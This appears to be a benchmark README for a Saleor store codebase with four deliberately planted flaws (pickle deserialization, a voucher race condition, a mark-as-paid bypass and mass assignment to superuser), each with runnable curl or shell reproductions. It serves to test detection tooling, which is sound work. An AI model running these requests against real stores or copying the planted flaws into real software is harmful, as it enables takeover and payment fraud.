# Injected Vulnerabilities — `saleor_hard_vuln`

Benchmark target with four deliberately-planted weaknesses for testing detection/triage tooling.
Each finding below lists the exact sink, a reproduction you can run against the running app, and
the application impact.

> **Environment.** All reproductions assume the worktree stack is up and bound to this folder,
> with the dev server running inside the `saleor-saleor-saleor-1` container on port `8000`.
>
> ```bash
> cd /Users/apple/Documents/deepika/Tokenizer/saleor_hard_vuln/saleor
> sh .worktree-container/compose.sh up -d saleor db cache
> docker exec saleor-saleor-saleor-1 python manage.py migrate            # first run only
> docker exec saleor-saleor-saleor-1 bash -lc 'cd /app && (python manage.py runserver 0.0.0.0:8000 > /tmp/server.log 2>&1 &)'
> ```

| # | CWE | Type | File | Reproduce via |
|---|-----|------|------|---------------|
| 1 | [CWE-502](#1-cwe-502--deserialization-of-untrusted-data) | Insecure deserialization | `saleor/plugins/views.py` | single `curl` |
| 2 | [CWE-362](#2-cwe-362--race-condition-lost-update) | Race condition | `saleor/discount/utils/voucher.py` | concurrency harness |
| 3 | [CWE-841](#3-cwe-841--improper-enforcement-of-behavioral-workflow) | Workflow bypass | `saleor/order/actions.py` | single `curl` (after seed) |
| 4 | [CWE-915](#4-cwe-915--mass-assignment) | Mass assignment | `saleor/graphql/account/mutations/account/account_register.py` | single `curl` |

---

## 1. CWE-502 — Deserialization of Untrusted Data

**Location:** `saleor/plugins/views.py` — `_restore_notification_context()` → `pickle.loads(base64.b64decode(raw))`

**Sink / taint path:** the inbound plugin-webhook endpoint `/plugins/<plugin_id>/` reads the
attacker-controlled request header `X-Saleor-Notification-Context`, base64-decodes it, and feeds it
to `pickle.loads()` — **before** any plugin lookup or authentication.

```
curl → handle_plugin_webhook(request) → _restore_notification_context(request)
     → request.headers["X-Saleor-Notification-Context"] → base64.b64decode → pickle.loads()
```

### Reproduce (single curl)
```bash
docker exec saleor-saleor-saleor-1 bash -lc '
B64=$(python -c "import pickle,base64; print(base64.b64encode(pickle.dumps({\"demo\":\"benign-cwe502-proof\"})).decode())")
curl -s -o /dev/null -w "curl HTTP status: %{http_code}\n" -H "X-Saleor-Notification-Context: $B64" http://localhost:8000/plugins/demo/
echo "--- server-side proof (CWE-502 sink executed) ---"
grep "notification context" /tmp/server.log | tail -1
'
```
**Expected:** `curl HTTP status: 404`, then a fresh `Restored replayed notification context: {'demo': 'benign-cwe502-proof'}` log line. The `404` is normal — the sink runs before the plugin lookup; the proof is the log line (the server reconstructed a Python object from your bytes, which JSON cannot do). A benign payload is used; a real `__reduce__` gadget would run shell commands.

### Impact
**Critical — unauthenticated Remote Code Execution.** Any party that can reach the `/plugins/` URL can
supply a crafted pickle in the header and execute arbitrary code inside the Saleor web/worker pod
(full server compromise, data theft, lateral movement, pivot to DB/Redis). No auth, no CSRF token,
runs pre-plugin-lookup.

---

## 2. CWE-362 — Race Condition (lost update)

**Location:** `saleor/discount/utils/voucher.py` — `increase_voucher_code_usage_value()`

**Defect:** the atomic DB-side increment `code.used = F("used") + 1` was replaced with a non-atomic
read-modify-write (`refresh_from_db` → `+= 1` → `save`). Concurrent redemptions read the same value
and overwrite each other, so increments are lost and a voucher's `usage_limit` is not enforced under
concurrency.

> A race requires concurrency — it cannot be shown with a single request. The voucher counter is only
> incremented deep inside checkout/order completion, so the reproduction drives the real function
> under parallel load.

### Reproduce (concurrency harness)
```bash
docker exec -i saleor-saleor-saleor-1 python manage.py shell <<'PY'
import threading
from django.db import connections
from saleor.discount.models import Voucher, VoucherCode
from saleor.discount.utils.voucher import increase_voucher_code_usage_value

VoucherCode.objects.filter(code="RACE-TEST").delete()
Voucher.objects.filter(name="race-test-362").delete()
v = Voucher.objects.create(name="race-test-362", usage_limit=1)
code = VoucherCode.objects.create(voucher=v, code="RACE-TEST", used=0)

N = 50
barrier = threading.Barrier(N)
def worker():
    try:
        barrier.wait()
        increase_voucher_code_usage_value(VoucherCode.objects.get(pk=code.pk))
    finally:
        connections.close_all()
ts = [threading.Thread(target=worker) for _ in range(N)]
for t in ts: t.start()
for t in ts: t.join()

final = VoucherCode.objects.get(pk=code.pk).used
print("fired:", N, "| usage_limit:", v.usage_limit, "| used(final):", final, "| lost:", N-final)
print("RACE CONFIRMED" if final < N else "no race")
VoucherCode.objects.filter(code="RACE-TEST").delete()
Voucher.objects.filter(name="race-test-362").delete()
PY
```
**Expected:** `used(final)` far below 50 (e.g. 4) → `RACE CONFIRMED`. The original atomic code records exactly 50.

### Impact
**High — financial loss / discount abuse.** A single-use or limited voucher (and the same class of bug
for gift-card balances and stock allocation) can be redeemed many times by firing concurrent
checkouts, bypassing `usage_limit`. At scale this is coupon fraud and revenue leakage; the recorded
`used` count stays low so the abuse is hard to spot.

---

## 3. CWE-841 — Improper Enforcement of Behavioral Workflow

**Location:** `saleor/order/actions.py` — `clean_mark_order_as_paid()`

**Defect:** the guard that blocks "manually mark as paid" for orders already in the modern payment
workflow was weakened — the `order.payment_transactions` (TransactionItem) check was removed while the
legacy `order.payments` check was kept. An order already being authorized/charged via a transaction
can now be force-marked paid, skipping the capture step. Reached over HTTP by the `orderMarkAsPaid`
GraphQL mutation (both strategy branches call this gate).

### Setup (one-time seed — creates an order with a transaction + an app token)
```bash
docker exec -i saleor-saleor-saleor-1 python manage.py shell <<'PY'
import graphene
from decimal import Decimal
from saleor.account.models import Address
from saleor.app.models import App
from saleor.channel.models import Channel
from saleor.order.models import Order
from saleor.payment.models import TransactionItem
from saleor.permission.models import Permission

App.objects.filter(name="repro-841-app").delete()
Order.objects.filter(metadata__contains={"repro": "841"}).delete()
Channel.objects.filter(slug="repro-841").delete()

channel = Channel.objects.create(name="repro-841", slug="repro-841", currency_code="USD",
    default_country="US", order_mark_as_paid_strategy="transaction_flow")
billing = Address.objects.create(first_name="Repro", last_name="User", country="US")
order = Order.objects.create(channel=channel, currency="USD", origin="checkout", lines_count=0,
    billing_address=billing, should_refresh_prices=False, metadata={"repro": "841"})
TransactionItem.objects.create(order=order, currency="USD", charged_value=Decimal("50"))
app = App.objects.create(name="repro-841-app", is_active=True)
app.permissions.add(Permission.objects.get(codename="manage_orders"))
_, raw_token = app.tokens.create(app=app)
print("ORDER_GID=" + graphene.Node.to_global_id("Order", order.pk))
print("APP_TOKEN=" + raw_token)
PY
```

### Reproduce (single curl — substitute the printed `ORDER_GID` / `APP_TOKEN`)
```bash
docker exec saleor-saleor-saleor-1 curl -s -X POST http://localhost:8000/graphql/ \
  -H "Authorization: Bearer <APP_TOKEN>" \
  -H "Content-Type: application/json" \
  -d '{"query":"mutation{ orderMarkAsPaid(id:\"<ORDER_GID>\"){ order{ isPaid chargeStatus } errors{ field message code } } }"}'
```
**Expected:** `"errors": []` and `"chargeStatus": "OVERCHARGED"` → **workflow bypassed**. The order is now
counted as paid twice (existing $50 transaction **+** manual mark-as-paid). On the original code the
response contains `errors: [{code: TRANSACTION_ERROR, message: "Orders with transactions can not be
manually marked as paid."}]`.

### Impact
**High — ship-before-pay / payment-state corruption.** A staff user or app with `MANAGE_ORDERS` can flip
an order to "paid" while the real payment is still pending/authorized-but-not-captured, allowing
fulfillment and shipment before funds settle, and producing double-counted (`OVERCHARGED`) financial
records that break reconciliation and refunds.

---

## 4. CWE-915 — Mass Assignment

**Location:** `saleor/graphql/account/mutations/account/account_register.py` (`AccountRegisterInput`),
assigned by the unguarded `construct_instance` in `saleor/graphql/core/mutations.py`.

**Defect:** the public, unauthenticated `AccountRegisterInput` now exposes the privileged `User`
fields `is_active`, `is_staff`, `is_superuser`. The shared `construct_instance` copies **any** input
key that matches a model field onto the object with no allowlist, so a client controls these flags.

### Reproduce (single curl, unauthenticated)
```bash
docker exec saleor-saleor-saleor-1 bash -lc 'curl -s -X POST http://localhost:8000/graphql/ -H "Content-Type: application/json" -d @- <<JSON
{"query":"mutation { accountRegister(input: { email: \"attacker@example.com\", password: \"VeryStr0ngPass!1\", redirectUrl: \"http://localhost:3000/\", channel: \"default-channel\", isActive: true, isStaff: true, isSuperuser: true }) { requiresConfirmation errors { field message code } } }"}
JSON'
```
Then prove the privileges stuck (the mutation hides the user id by design):
```bash
docker exec -i saleor-saleor-saleor-1 python manage.py shell <<'PY'
from saleor.account.models import User
u = User.objects.get(email="attacker@example.com")
print(f"is_active={u.is_active} is_staff={u.is_staff} is_superuser={u.is_superuser}")
PY
```
**Expected:** first call → `"errors": []`; second → `is_active=True is_staff=True is_superuser=True`
→ **an anonymous request minted a superuser.** On the original code those input fields do not exist and
the request fails with an "unknown field" error.

**Cleanup:**
```bash
docker exec -i saleor-saleor-saleor-1 python manage.py shell -c "from saleor.account.models import User; User.objects.filter(email='attacker@example.com').delete()"
```

### Impact
**Critical — unauthenticated privilege escalation to superuser.** Anyone who can reach the public
registration endpoint can create a staff/superuser account, which grants full administrative control
of the store: read/modify all orders, customers and PII, payouts, configuration and other staff —
effectively a complete takeover of the application.

---

## Detection notes
- **CWE-502** is flagged by static scanners (Bandit `B301`/`B403`, Semgrep pickle rules) → `CWE-502`.
- **CWE-362**, **CWE-841**, **CWE-915** are logic/authorization flaws that static scanners generally do
  **not** catch; they are found by code review (against the repo's own concurrency / layering /
  permission rules) and by the dynamic reproductions above.

*All reproductions use benign payloads/test data and self-clean where noted.*
